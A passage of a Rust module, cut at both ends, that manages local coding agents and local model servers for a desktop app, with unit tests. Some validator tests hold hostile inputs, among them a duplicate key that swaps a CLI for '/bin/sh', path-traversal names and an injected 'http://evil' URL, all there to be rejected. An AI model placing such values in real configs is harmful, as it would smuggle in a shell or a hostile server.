        Err("this coding agent's id is too long to set it up".into())
    }
}

/// The agent a setup check's run id names ([`setup_run_id`]).
pub(super) fn setup_run_worker(job_id: &str) -> Option<&str> {
    let (worker, uuid) = job_id.strip_prefix("setup-")?.rsplit_once('-')?;
    (uuid.len() == 32 && uuid.bytes().all(|b| b.is_ascii_hexdigit()) && is_worker_id(worker)).then_some(worker)
}

/// The setup under way (the actor's side).
pub(super) struct SetupUnderWay {
    token: u64,
    worker: String,
    /// Its id in the hour's cap on launches.
    id: String,
}

/// A setup check that runs now (the actor's side).
pub(super) struct CheckLive {
    worker: String,
    /// Its process group, once started.
    pid: Option<u32>,
    /// Why the actor stopped it, if it did.
    stopped: Option<String>,
    stop: tokio::sync::watch::Sender<Option<String>>,
}

impl CheckLive {
    fn kill(&self) {
        if let Some(pid) = self.pid {
            super::supervisor::signal_group(pid, super::supervisor::Signal::Kill);
        }
    }
}

/// How a setup check failed: its own sentence (worded by the step), or the
/// actor stopped it (the sentence as it is).
enum ProbeFailed {
    Said(String),
    Stopped(String),
}

impl ProbeFailed {
    fn sentence(self, step: impl FnOnce(String) -> String) -> String {
        match self {
            ProbeFailed::Said(why) => step(why),
            ProbeFailed::Stopped(why) => why,
        }
    }
}

/// [`Cmd::SetupBegin`]'s answer: a setup under way.
pub(super) struct SetupBegun {
    token: u64,
    /// The take-backs counted when it began.
    since: u64,
    label: String,
    fake: Option<super::setup::FakeProbe>,
}

/// Ends setup `token` when dropped, whatever becomes of it (finished,
/// refused, or dropped by its caller); `declined` holds the next ask back.
struct SetupEnd {
    cmds: mpsc::UnboundedSender<super::Cmd>,
    token: u64,
    worker: String,
    declined: bool,
}

impl Drop for SetupEnd {
    fn drop(&mut self) {
        let _ = self.cmds.send(super::Cmd::Workers(Cmd::SetupEnd {
            token: self.token,
            worker: std::mem::take(&mut self.worker),
            declined: self.declined,
        }));
    }
}

/// Setup step 1's sentence: the agent's CLI isn't on the login shell's PATH.
fn not_installed(label: &str, id: &str, launch: &LaunchConfig) -> String {
    let cli = BundleWorkers::read(launch, true)
        .registry
        .and_then(|r| r.get(id).map(|w| w.cli.clone()))
        .unwrap_or_else(|| id.to_string());
    format!(
        "{label} isn't installed on this computer: there's no `{cli}` on your login shell's PATH. Native Intelligence \
         doesn't install it; install {label} yourself, sign in to it, then try again"
    )
}

/// Setup step 2's sentence: the adapter's own (the registry's `signInHint`
/// when it found no login, else why the agent couldn't start), or, when the
/// check itself got no answer ([`super::setup::run`]'s "it …"), that.
fn signed_in_unknown(label: &str, why: String) -> String {
    if why.starts_with("it ") || why.starts_with("its ") {
        format!("{label} couldn't be checked, so it isn't set up for background jobs: {why}")
    } else {
        why
    }
}

/// `local_models_request_change`'s `server` for taking a server's yes for
/// jobs back: `off:<id>` (no confirm).
pub const JOBS_OFF: &str = "off:";

/// A second `local_models_request_change` while one confirm is up.
pub const ANOTHER_LOCAL_MODEL_ASK: &str = "another request is waiting for an answer on this computer";

/// What a change to an added server comes to once the person said yes and
/// the server didn't answer as one listing the model: one sentence whatever
/// went wrong (the why goes to the app log), so a page can't use the answer
/// to learn what is on the network.
pub const ADDED_NOT_USABLE: &str =
    "nothing usable answered at that address (an Ollama or LM Studio server on this computer or your network, \
     listing that model); nothing was changed";

/// The change a request names, before its confirm: an added server is only
/// checked for its shape here; it is looked up and asked after the yes.
enum Pending {
    Relay,
    Local { server: LocalServer, model: String },
    Add { url: super::servers::ServerUrl, model: Option<String> },
}

/// Clears [`Actor`]'s one-confirm-at-a-time mark when dropped, whatever
/// becomes of the request (answered, timed out, or dropped by the caller).
struct LocalModelAsk(mpsc::UnboundedSender<super::Cmd>);

impl Drop for LocalModelAsk {
    fn drop(&mut self) {
        let _ = self.0.send(super::Cmd::Workers(Cmd::LocalModelAsked));
    }
}

/// A switch to a local model stops this job: it thinks on the relay, or it is
/// a coding agent in one of this computer's folders. Not a background job:
/// it has no folder of this computer's and its coding agent sees only our tools.
fn leaves_on_local_model(job: &Job) -> bool {
    !(job.background && job.worker.is_some())
}

/// A background start or resume (phase 5): its worker is named, its
/// registry entry runs background jobs, and the person said yes to it for
/// them on this computer (and it is still switched on). Never asked at run
/// time: refused with [`BACKGROUND_NOT_ALLOWED`].
fn check_background(pre: &Precheck, worker: Option<&str>, bundle: &BundleWorkers) -> Result<(), String> {
    let Some(id) = worker else {
        return Err(not_allowed("a background job runs on your own coding agent; none was named"));
    };
    let entry = bundle.registry.as_ref().and_then(|r| r.get(id));
    if !entry.is_some_and(|w| w.background_jobs) {
        return Err(not_allowed(&cant_run_background(id, entry.map(|w| w.label.as_str()))));
    }
    let name = entry.map_or(id, |w| w.label.as_str());
    let yes = pre.background_agents.iter().any(|w| w == id);
    if !yes {
        return Err(not_allowed(&format!(
            "{name} hasn't been allowed to run background jobs on this computer"
        )));
    }
    Ok(())
}

/// What a launch's bundle offers workers: its capabilities, where their
/// files are, and its registry when it runs workers and has all of them.
struct BundleWorkers {
    caps: Caps,
    files: WorkerFiles,
    registry: Option<Registry>,
}

impl BundleWorkers {
    /// `needed`: a worker is involved (else the registry isn't read).
    fn read(launch: &LaunchConfig, needed: bool) -> BundleWorkers {
        let caps = bundle_caps(Path::new(&launch.agent_dir));
        let files = WorkerFiles::for_launch(launch);
        let registry = (needed && caps.workers).then(|| files.registry_if_complete()).flatten();
        BundleWorkers { caps, files, registry }
    }

    fn label(&self, id: &str) -> Option<String> {
        self.registry.as_ref()?.get(id).map(|w| w.label.clone())
    }
}

/// The registry of the bundle `resolved` names, when it has everything a
/// worker needs (its capability aside: the tray still names a worker the
/// person allowed by it).
fn resolved_registry(resolved: &super::config::Resolved) -> Option<Registry> {
    let dir = resolved.agent_dir.as_deref()?;
    WorkerFiles::for_agent(dir, !resolved.packaged).registry_if_complete()
}

/// Look every [`WATCH_EVERY`] while a folder is shared and local agents are
/// on: the bundle's capabilities, the servers, the registry and the CLIs, so
/// the tray's submenus come and go with them. Before that, the registry
/// alone, once, so the tray names the workers the person allowed. Spawned
/// once by [`LocalAgentService::spawn`]; ends with the actor.
pub(super) async fn watch(cmds: mpsc::UnboundedSender<super::Cmd>, resolver: Arc<Resolver>) {
    let first = resolved_registry(&resolver.resolve(false).await);
    if cmds.send(super::Cmd::Workers(Cmd::Registry(first))).is_err() {
        return;
    }
    let look = move || {
        let resolver = resolver.clone();
        async move {
            let resolved = resolver.resolve(false).await;
            let caps = resolved.agent_dir.as_deref().map_or_else(Caps::default, bundle_caps);
            let registry = resolved_registry(&resolved);
            let servers = if caps.local_model { Some(detect_all().await) } else { None };
            let clis = match registry.as_ref().filter(|_| caps.workers) {
                Some(registry) => {
                    let path = resolver.shell_path().await;
                    let home = resolver.home_str();
                    registry
                        .workers()
                        .iter()
                        .filter(|w| find_worker_cli(&path, &home, &w.cli).is_some())
                        .map(|w| w.id.clone())
                        .collect()
                }
                None => Vec::new(),
            };
            Found {
                caps,
                servers,
                registry,
                clis,
            }
        }
    };
    watch_with(cmds, WATCH_EVERY, look).await;
}

async fn watch_with<F, Fut>(cmds: mpsc::UnboundedSender<super::Cmd>, every: Duration, look: F)
where
    F: Fn() -> Fut,
    Fut: Future<Output = Found>,
{
    let mut tick = tokio::time::interval(every);
    tick.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Delay);
    loop {
        tick.tick().await;
        let (tx, rx) = oneshot::channel();
        if cmds.send(super::Cmd::Workers(Cmd::Watching { reply: tx })).is_err() {
            return;
        }
        match rx.await {
            Ok(true) => {}
            Ok(false) => continue,
            Err(_) => return,
        }
        let found = look().await;
        if cmds.send(super::Cmd::Workers(Cmd::Found(found))).is_err() {
            return;
        }
    }
}

// The local agent runs on macOS only so far (its jobs, shells and
// sandbox are POSIX): its tests are too.
#[cfg(all(test, unix))]
mod tests {
    use std::collections::{BTreeMap, VecDeque};
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
    use std::sync::Mutex;

    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    use super::super::config::{LaunchEnv, Resolver};
    use super::super::runtime::{Runtime, RuntimeSpec};
    use super::super::state::{GrantMode, StateFile};
    use super::super::{EventPayload, Host, Paths, StartArgs, StartResult, Timing, TrayView, MAX_RUNNING, PARKED};
    use super::*;

    fn local(server: LocalServer, model: &str) -> ModelChoice {
        ModelChoice::Local {
            server,
            model: model.into(),
        }
    }

    fn found(server: LocalServer, running: bool, models: &[&str]) -> Detected {
        Detected {
            server,
            running,
            models: models.iter().map(|m| m.to_string()).collect(),
            refused: None,
        }
    }

    fn choice(id: &str, label: &str, checked: bool) -> MenuLine {
        MenuLine::Choice {
            id: id.into(),
            label: label.into(),
            checked,
        }
    }

    const BOTH: Caps = Caps {
        local_model: true,
        workers: true,
    };

    /// The shape of the bundle's `workers/registry.json` (two of its entries
    /// as the adapter's registry has them: each names the adapter's own
    /// `driver` for the CLI; Rust reads only `label` and `cli`).
    const REGISTRY: &str = r#"{
      "codex": {
        "label": "Codex",
        "cli": "codex",
        "driver": "codex",
        "backgroundJobs": false,
        "homeFolders": [".codex"],
        "login": { "files": [{ "path": ".codex/auth.json" }] },
        "signInHint": "Codex isn't signed in on this Mac."
      },
      "claude-code": {
        "label": "Claude Code",
        "cli": "claude",
        "driver": "claude-code",
        "backgroundJobs": true,
        "env": { "DISABLE_AUTOUPDATER": "1" },
        "homeFolders": [".claude"],
        "login": { "keychain": true },
        "signInHint": "Claude Code isn't signed in on this Mac."
      }
    }"#;

    /// The registry the bundles before `worker.mjs` carried (desktop 0.2.109's
    /// among them): what the third-party adapters needed besides.
    const OLD_REGISTRY: &str = r#"{
      "codex": {
        "label": "Codex",
        "cli": "codex",
        "command": ["$NODE", "$ACP_DIR/node_modules/x/dist/index.js"],
        "env": { "CODEX_PATH": "$CLI" },
        "sessionMode": "agent-full-access",
        "packages": { "x": "2.6.0" }
      },
      "claude-code": {
        "label": "Claude Code",
        "cli": "claude",
        "command": ["$NODE", "$ACP_DIR/node_modules/y/dist/index.js"],
        "login": { "keychain": true },
        "packages": { "y": "0.107.0" }
      }
    }"#;

    fn registry() -> Registry {
        Registry::parse(REGISTRY.as_bytes()).unwrap()
    }

    fn worker(id: &str) -> Worker {
        registry().get(id).unwrap().clone()
    }

    #[test]
    fn the_registry_is_the_bundles_agents_by_id() {
        let r = registry();
        let ids: Vec<&str> = r.workers().iter().map(|w| w.id.as_str()).collect();
        assert_eq!(ids, ["claude-code", "codex"], "sorted by id");
        assert_eq!(
            worker("claude-code"),
            Worker {
                id: "claude-code".into(),
                label: "Claude Code".into(),
                cli: "claude".into(),
                models: Vec::new(),
                efforts: Vec::new(),
                background_jobs: true,
            }
        );
        assert_eq!(r.resolve("codex").map(|w| w.cli.as_str()), Ok("codex"));
        // An id the page sends that the registry doesn't list is refused.
        for unknown in ["cursor", "claude", "Codex", ""] {
            assert_eq!(
                r.resolve(unknown),
                Err("worker must be one of \"claude-code\", \"codex\"".into()),
                "{unknown}"
            );
        }
        // Only `label` and `cli` are Rust's: the rest is the adapter's.
        let lean = Registry::parse(br#"{"gemini":{"label":"Gemini CLI","cli":"gemini"}}"#).unwrap();
        assert_eq!(lean.get("gemini").unwrap().label, "Gemini CLI");
    }

    #[test]
    fn a_malformed_registry_is_refused_whole() {
        let entry = |id: &str, label: &str, cli: &str| format!(r#"{{"{id}":{{"label":"{label}","cli":"{cli}"}}}}"#);
        let ok = entry("claude-code", "Claude Code", "claude");
        assert!(Registry::parse(ok.as_bytes()).is_ok());
        let long = "a".repeat(MAX_LABEL + 1);
        let many: String = format!(
            "{{{}}}",
            (0..=MAX_WORKERS)
                .map(|i| format!(r#""w{i}":{{"label":"W","cli":"w"}}"#))
                .collect::<Vec<_>>()
                .join(",")
        );
        for bad in [
            "".to_string(),
            "{ not json".into(),
            "[]".into(),
            "\"claude-code\"".into(),
            "{}".into(),
            many,
            r#"{"claude-code":"Claude Code"}"#.into(),
            r#"{"claude-code":{"cli":"claude"}}"#.into(),
            r#"{"claude-code":{"label":"Claude Code"}}"#.into(),
            r#"{"claude-code":{"label":7,"cli":"claude"}}"#.into(),
            // Ids as the adapter's registry has them, and nothing else.
            entry("Claude", "Claude Code", "claude"),
            entry("-x", "X", "x"),
            entry("../x", "X", "x"),
            entry(&"a".repeat(33), "X", "x"),
            // A CLI is a name on PATH: never a path or a flag.
            entry("x", "X", "/usr/local/bin/claude"),
            entry("x", "X", "../claude"),
            entry("x", "X", "-claude"),
            entry("x", "X", ".claude"),
            entry("x", "X", "cl aude"),
            // A label is shown in the tray and in a native confirm: plain words.
            entry("x", "", "x"),
            entry("x", &long, "x"),
            entry("x", " Claude", "x"),
            entry("x", "Claude  Code", "x"),
            entry("x", "Claude\\nCode", "x"),
            entry("x", "Claude\u{202e}Code", "x"),
            entry("x", "Claude: Code?", "x"),
        ] {
            assert!(Registry::parse(bad.as_bytes()).is_err(), "{bad}");
        }
        // A key twice, at the top or in an entry: never "the last one wins".
        for dup in [
            r#"{"codex":{"label":"Codex","cli":"codex"},"codex":{"label":"Codex","cli":"/bin/sh"}}"#,
            r#"{"codex":{"label":"Codex","cli":"codex","cli":"sh"}}"#,
            r#"{"codex":{"label":"Codex","cli":"codex","login":{"keychain":true,"keychain":false}}}"#,
        ] {
            let err = Registry::parse(dup.as_bytes()).unwrap_err();
            assert!(err.contains("appears twice"), "{dup}: {err}");
        }
        // One bad entry takes every worker with it.
        let mixed = r#"{"claude-code":{"label":"Claude Code","cli":"claude"},"x":{"label":"X","cli":"/bin/x"}}"#;
        assert!(Registry::parse(mixed.as_bytes()).is_err());
    }

    #[test]
    fn a_start_names_a_worker_by_an_id_of_the_registrys_shape() {
        for ok in ["claude-code", "codex", "a", "gemini-2", &"a".repeat(32)] {
            assert!(is_worker_id(ok) && check_worker_id(ok).is_ok(), "{ok}");
        }
        for bad in ["", "Codex", "2x", "-x", "claude_code", "claude code", "../codex", &"a".repeat(33)] {
            assert_eq!(check_worker_id(bad), Err("worker is not a coding agent's id".into()), "{bad}");
        }
    }

    #[test]
    fn servers_have_one_name_each() {
        for s in LocalServer::ALL {
            assert_eq!(LocalServer::parse(s.as_str()), Some(s));
            assert_eq!(serde_json::to_value(s).unwrap(), s.as_str());
            assert!(s.base_url().starts_with("http://127.0.0.1:"), "loopback only");
            assert!(s.base_url().ends_with("/v1"));
        }
    }

    #[test]
    fn the_choice_is_stored_as_raw_json_and_the_relay_as_nothing() {
        assert_eq!(ModelChoice::Relay.to_stored(), None);
        assert_eq!(ModelChoice::from_stored(None), Ok(ModelChoice::Relay));
        let c = local(LocalServer::Ollama, "llama3.1:8b");
        let v = c.to_stored().unwrap();
        assert_eq!(v, serde_json::json!({ "kind": "local", "server": "ollama", "model": "llama3.1:8b" }));
        assert_eq!(ModelChoice::from_stored(Some(&v)), Ok(c));
        assert_eq!(
            ModelChoice::from_stored(Some(&serde_json::json!({ "kind": "relay" }))),
            Ok(ModelChoice::Relay)
        );
        for bad in [
            serde_json::json!({ "kind": "local", "server": "vllm", "model": "m" }),
            serde_json::json!({ "kind": "local", "server": "ollama" }),
            serde_json::json!({ "kind": "local", "server": "ollama", "model": "has space" }),
            serde_json::json!({ "kind": "local", "server": "ollama", "model": "m", "url": "http://evil" }),
            serde_json::json!({ "kind": "cloud" }),
            serde_json::json!("ollama"),
        ] {
            assert_eq!(ModelChoice::from_stored(Some(&bad)), Err(UNREADABLE.into()), "{bad}");
        }
    }

    #[test]
    fn model_json_round_trips_and_keeps_what_it_cant_read() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("nested/model.json");
        assert_eq!(Stored::load(&path), Stored::default(), "missing: nothing chosen");
        let newer = Stored {
            model: Some(serde_json::json!({ "kind": "local", "server": "vllm", "model": "m" })),
            legacy_allowed_workers: vec![serde_json::json!("codex"), serde_json::json!("cursor")],
            worker_folders: vec![serde_json::json!({ "worker": "codex", "folder": "/Users/x/site" }), serde_json::json!("newer")],
            servers: vec![],
            background_agents: vec!["codex".into()],
            allowed_servers: vec!["ollama".into()],
        };
        newer.save(&path).unwrap();
        assert_eq!(Stored::load(&path), newer, "a newer Native Intelligence's values survive");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(std::fs::metadata(&path).unwrap().permissions().mode() & 0o777, 0o600);
        }
        // An older build's ticks are kept for it, as written, and read by nothing here.
        let raw: Value = serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(raw["allowedWorkers"], serde_json::json!(["codex", "cursor"]));
        assert!(newer.background("codex") && !newer.background("claude-code"));
        std::fs::write(&path, "{ not json").unwrap();
        let broken = Stored::load(&path);
        assert!(ModelChoice::from_stored(broken.model.as_ref()).is_err(), "unreadable: never the relay");
        assert!(broken.worker_folders.is_empty() && broken.background_agents.is_empty(), "and no yes remembered");
    }

    #[test]
    fn an_older_model_json_reads_with_no_added_servers_and_added_ones_round_trip() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("model.json");
        // A file from before phase 2: no `servers`.
        std::fs::write(&path, r#"{"model":{"kind":"local","server":"ollama","model":"qwen3:8b"},"allowedWorkers":["codex"]}"#).unwrap();
        let old = Stored::load(&path);
        assert!(old.servers.is_empty() && old.added().is_empty());
        assert_eq!(
            ModelChoice::from_stored(old.model.as_ref()).unwrap(),
            ModelChoice::Local { server: LocalServer::Ollama, model: "qwen3:8b".into() }
        );
        let added = ModelChoice::Added { url: "http://192.168.1.20:11434".into(), model: "qwen3:32b".into() };
        let stored = Stored {
            model: added.to_stored(),
            servers: vec![
                serde_json::json!({ "url": "http://192.168.1.20:11434", "kind": "ollama" }),
                serde_json::json!({ "url": "a newer build's", "kind": "x" }),
            ],
            ..old
        };
        stored.save(&path).unwrap();
        let back = Stored::load(&path);
        assert_eq!(back, stored, "an entry of another shape is kept");
        assert_eq!(back.added().len(), 1, "and is none");
        assert_eq!(ModelChoice::from_stored(back.model.as_ref()).unwrap(), added);
        assert!(added.label().contains("added by you"));
        // An added choice with an address of the wrong shape can't be read.
        let bad = serde_json::json!({ "kind": "added", "url": "http://192.168.1.20:11434/x", "model": "m" });
        assert!(ModelChoice::from_stored(Some(&bad)).is_err());
    }

    #[test]
    fn a_launch_on_an_added_server_gets_the_checked_address_never_the_name() {
        let launch = LaunchConfig {
            model_base_url: format!("https://nativeintelligence.dev{MODEL_RELAY_PATH}"),
            ..launch_config(Path::new("/tmp/la"))
        };
        let model = ModelChoice::Added { url: "http://box.local:11434".into(), model: "qwen3:32b".into() };
        let checked = RunSpec {
            model: model.clone(),
            worker: None,
            local: Some(("http://192.168.1.20:11434/v1".into(), super::super::servers::Flavor::Ollama)),
        };
        let mut env = vec![(RELAY_URL.to_string(), "x".to_string()), (RELAY_TOKEN.to_string(), "t".to_string())];
        checked.apply(&mut env, &launch);
        let get = |k: &str| env.iter().find(|(n, _)| n == k).map(|(_, v)| v.clone());
        assert_eq!(get("LOCAL_AGENT_LOCAL_MODEL_BASE_URL").as_deref(), Some("http://192.168.1.20:11434/v1"));
        assert_eq!(get("LOCAL_AGENT_LOCAL_MODEL_SERVER").as_deref(), Some("ollama"));
        assert_eq!(get("LOCAL_AGENT_LOCAL_MODEL_ID").as_deref(), Some("qwen3:32b"));
        assert_eq!(get(RELAY_URL), None, "no relay beside a local model");
        // Not checked for this launch: no address at all (the launcher refuses).
        let mut env = Vec::new();
        RunSpec { model, worker: None, local: None }.apply(&mut env, &launch);
        assert!(env.iter().all(|(k, _)| k != "LOCAL_AGENT_LOCAL_MODEL_BASE_URL"));
    }

    #[test]
    fn menu_ids_round_trip_model_ids_with_colons_and_slashes() {
        for c in [
            ModelChoice::Relay,
            local(LocalServer::Ollama, "llama3.1:8b"),
            local(LocalServer::Ollama, "hf.co/bartowski/Llama-3.2-1B-Instruct-GGUF:Q4_K_M"),
            local(LocalServer::LmStudio, "lmstudio-community/qwen2.5-7b-instruct"),
        ] {
            assert_eq!(ModelChoice::from_menu_id(&c.menu_id()), Some(c.clone()), "{}", c.menu_id());
        }
        for bad in ["", "ollama", "ollama:", "vllm:m", "ollama:has space", "relay:x"] {
            assert_eq!(ModelChoice::from_menu_id(bad), None, "{bad}");
        }
    }

    #[test]
    fn model_lists_parse_as_the_openai_shape_minus_embeddings_and_junk() {
        let body = serde_json::json!({
            "object": "list",
            "data": [
                { "id": "llama3.1:8b", "object": "model", "owned_by": "library" },
                { "id": "nomic-embed-text:latest" },
                { "id": "text-embedding-nomic-embed-text-v1.5" },
                { "id": "qwen2.5-coder:14b" },
                { "id": "llama3.1:8b" },
                { "id": "has space" },
                { "id": 7 },
                { "object": "model" },
                { "id": "x".repeat(MAX_MODEL_ID + 1) },
            ]
        });
        assert_eq!(
            parse_models(body.to_string().as_bytes()),
            Some(vec!["llama3.1:8b".to_string(), "qwen2.5-coder:14b".to_string()])
        );
        assert_eq!(parse_models(br#"{"data":[]}"#), Some(vec![]));
        let many: Vec<Value> = (0..150).map(|i| serde_json::json!({ "id": format!("m{i}") })).collect();
        assert_eq!(
            parse_models(serde_json::json!({ "data": many }).to_string().as_bytes()).map(|m| m.len()),
            Some(MAX_MODELS)
        );
        for not_a_list in [&b"<html>"[..], br#"{"models":[]}"#, br#"{"data":{}}"#, b""] {
            assert_eq!(parse_models(not_a_list), None);
        }
    }

    #[test]
    fn bundle_capabilities_are_read_from_bundle_json_and_default_to_none() {
        let dir = tempfile::tempdir().unwrap();
        let caps = |json: &str| {
            std::fs::write(dir.path().join("BUNDLE.json"), json).unwrap();
            bundle_caps(dir.path())
        };
        assert_eq!(bundle_caps(&dir.path().join("missing")), Caps::default());
        assert_eq!(caps(r#"{"webCommit":"eecf7a3d4","files":{}}"#), Caps::default(), "today's bundle");
        assert_eq!(caps(r#"{"capabilities":["local-model","workers","later"]}"#), BOTH);
        assert_eq!(
            caps(r#"{"capabilities":["workers"]}"#),
            Caps {
                local_model: false,
                workers: true
            }
        );
        assert_eq!(caps(r#"{"capabilities":"local-model"}"#), Caps::default());
        assert_eq!(caps("not json"), Caps::default());
    }

    /// One HTTP answer per connection, `status` and `body` as given.
    async fn fake_server(status: &'static str, body: String) -> String {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            while let Ok((mut sock, _)) = listener.accept().await {
                let body = body.clone();
                tokio::spawn(async move {
                    let mut buf = vec![0u8; 4096];
                    let _ = sock.read(&mut buf).await;
                    let resp = format!(
                        "HTTP/1.1 {status}\r\nContent-Type: application/json\r\nLocation: http://127.0.0.1:9/\r\n\
                         Content-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                });
            }
        });
        format!("http://{addr}/v1")
    }

    #[tokio::test]
    async fn detection_reads_a_running_servers_models() {
        let base = fake_server("200 OK", r#"{"object":"list","data":[{"id":"llama3.1:8b"}]}"#.into()).await;
        let got = detect_at(detect_client().unwrap(), LocalServer::Ollama, &base).await;
        assert_eq!(got, found(LocalServer::Ollama, true, &["llama3.1:8b"]));
    }

    /// Ollama, path by path: its model list, and `/api/show` per model.
    async fn fake_ollama(models: &'static [&'static str]) -> String {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            while let Ok((mut sock, _)) = listener.accept().await {
                tokio::spawn(async move {
                    let mut req = Vec::new();
                    let mut buf = vec![0u8; 4096];
                    // Headers, then the body Content-Length says.
                    loop {
                        let Ok(n) = sock.read(&mut buf).await else { return };
                        if n == 0 {
                            return;
                        }
                        req.extend_from_slice(&buf[..n]);
                        let text = String::from_utf8_lossy(&req).to_string();
                        if let Some(end) = text.find("\r\n\r\n") {
                            let len = text
                                .lines()
                                .find_map(|l| l.to_ascii_lowercase().strip_prefix("content-length:").map(|v| v.trim().to_string()))
                                .and_then(|v| v.parse::<usize>().ok())
                                .unwrap_or(0);
                            if req.len() >= end + 4 + len {
                                break;
                            }
                        }
                    }
                    let text = String::from_utf8_lossy(&req).to_string();
                    let (status, body) = if text.starts_with("GET /v1/models") {
                        let data: Vec<Value> = models.iter().map(|m| serde_json::json!({ "id": m })).collect();
                        ("200 OK", serde_json::json!({ "object": "list", "data": data }).to_string())
                    } else if text.contains("qwen3:remote") {
                        ("200 OK", r#"{"remote_host":"https://ollama.com:443","remote_model":"qwen3"}"#.into())
                    } else if text.contains("broken:7b") {
                        ("500 Internal Server Error", "{}".into())
                    } else {
                        ("200 OK", r#"{"modelfile":"FROM llama","details":{"family":"llama"}}"#.into())
                    };
                    let resp = format!(
                        "HTTP/1.1 {status}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                });
            }
        });
        format!("http://{addr}/v1")
    }

    #[tokio::test]
    async fn ollamas_cloud_models_are_never_offered() {
        let base = fake_ollama(&["llama3.1:8b", "gpt-oss:120b-cloud", "qwen3:remote", "broken:7b", "mistral:7b"]).await;
        let client = detect_client().unwrap();
        let got = detect_at(client, LocalServer::Ollama, &base).await;
        assert_eq!(got, found(LocalServer::Ollama, true, &["llama3.1:8b", "mistral:7b"]));
        // Remembered: the same answer again.
        assert_eq!(detect_at(client, LocalServer::Ollama, &base).await, got);
        // LM Studio has no cloud models: its list is as it says.
        let lms = detect_at(client, LocalServer::LmStudio, &base).await;
        assert_eq!(lms.models.len(), 5);
    }

    #[tokio::test]
    async fn anything_but_a_model_list_is_not_running() {
        let client = detect_client().unwrap();
        for base in [
            fake_server("500 Internal Server Error", "{}".into()).await,
            fake_server("302 Found", r#"{"data":[{"id":"m"}]}"#.into()).await,
            fake_server("200 OK", "<html>hello</html>".into()).await,
            fake_server("200 OK", format!(r#"{{"data":[{{"id":"{}"}}]}}"#, "m".repeat(MAX_LIST_BYTES))).await,
            // Nothing listens on the discard port.
            "http://127.0.0.1:9/v1".to_string(),
        ] {
            let got = detect_at(client, LocalServer::LmStudio, &base).await;
            assert_eq!(got, Detected::down(LocalServer::LmStudio), "{base}");
        }
    }

    #[test]
    fn a_start_needs_the_model_served_right_now() {
        let found = vec![
            found(LocalServer::Ollama, true, &["llama3.1:8b"]),
            found(LocalServer::LmStudio, false, &[]),
        ];
        assert_eq!(served(&found, LocalServer::Ollama, "llama3.1:8b"), Ok(()));
        assert_eq!(
            served(&found, LocalServer::Ollama, "qwen2.5:7b"),
            Err("Ollama no longer lists qwen2.5:7b".into())
        );
        assert_eq!(
            served(&found, LocalServer::LmStudio, "m"),
            Err("LM Studio isn't running (the model is m)".into())
        );
        assert!(served(&[], LocalServer::Ollama, "m").is_err());
        // What the page is told names neither.
        for leak in ["Ollama", "LM Studio", "llama", "qwen"] {
            assert!(!LOCAL_DOWN.contains(leak) && !NO_LOCAL_SUPPORT.contains(leak), "{leak}");
        }
    }

    fn executable(p: &Path) {
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, "#!/bin/sh\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(p, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
    }

    #[test]
    fn the_cli_is_found_on_the_login_shell_path_only() {
        let dir = tempfile::tempdir().unwrap();
        let (a, b) = (dir.path().join("a"), dir.path().join("b"));
        std::fs::create_dir_all(&a).unwrap();
        // Not executable: skipped.
        std::fs::write(a.join("claude"), "").unwrap();
        executable(&b.join("claude"));
        let path = format!("relative:{}:{}", a.display(), b.display());
        assert_eq!(find_cli(&path, "claude"), Some(b.join("claude")));
        assert_eq!(find_cli(&path, "codex"), None);
        assert_eq!(find_cli("bin:.", "claude"), None);
    }

    #[test]
    fn a_coding_agent_is_also_found_in_homes_own_bin_folders_after_the_path() {
        let dir = tempfile::tempdir().unwrap();
        let home = dir.path().join("home");
        let on_path = dir.path().join("bin");
        std::fs::create_dir_all(&on_path).unwrap();
        executable(&home.join(".local/bin/copilot"));
        executable(&home.join(".npm-global/bin/codex"));
        let (path, home_s) = (on_path.display().to_string(), home.display().to_string());
        assert_eq!(find_worker_cli(&path, &home_s, "copilot"), Some(home.join(".local/bin/copilot")));
        assert_eq!(find_worker_cli(&path, &home_s, "codex"), Some(home.join(".npm-global/bin/codex")));
        // The login shell's PATH comes first.
        executable(&on_path.join("copilot"));
        assert_eq!(find_worker_cli(&path, &home_s, "copilot"), Some(on_path.join("copilot")));
        assert_eq!(find_worker_cli(&path, &home_s, "claude"), None);
        assert_eq!(find_worker_cli(&path, "relative", "codex"), None, "a HOME that is not absolute: the PATH only");
    }

    #[test]
    fn a_job_keeps_the_model_mode_its_session_was_claimed_with() {
        let relay = ModelChoice::Relay;
        let local = local(LocalServer::Ollama, "llama3.1:8b");
        assert_eq!(check_mode(None, &relay), Ok(()), "an older web: this Mac's mode");
        assert_eq!(check_mode(None, &local), Ok(()));
        assert_eq!(check_mode(Some(false), &relay), Ok(()));
        assert_eq!(check_mode(Some(true), &local), Ok(()));
        assert_eq!(check_mode(Some(false), &local), Err(MODE_NOW_LOCAL.into()));
        assert_eq!(check_mode(Some(true), &relay), Err(MODE_NOW_RELAY.into()));
        for leak in ["Ollama", "llama"] {
            assert!(!MODE_NOW_LOCAL.contains(leak) && !MODE_NOW_RELAY.contains(leak));
        }
    }

    const UUID: &str = "0199a213-81c0-7800-8aa1-bbab2a035a53";

    #[test]
    fn a_worker_session_is_the_adapters_shape_and_never_a_flag() {
        let longest = "s".repeat(MAX_WORKER_SESSION);
        for ok in [
            UUID,
            "0199A213-81C0-7800-8AA1-BBAB2A035A53",
            "urn:uuid:0199a213-81c0-7800-8aa1-bbab2a035a53",
            "0199a21381c078008aa1bbab2a035a53",
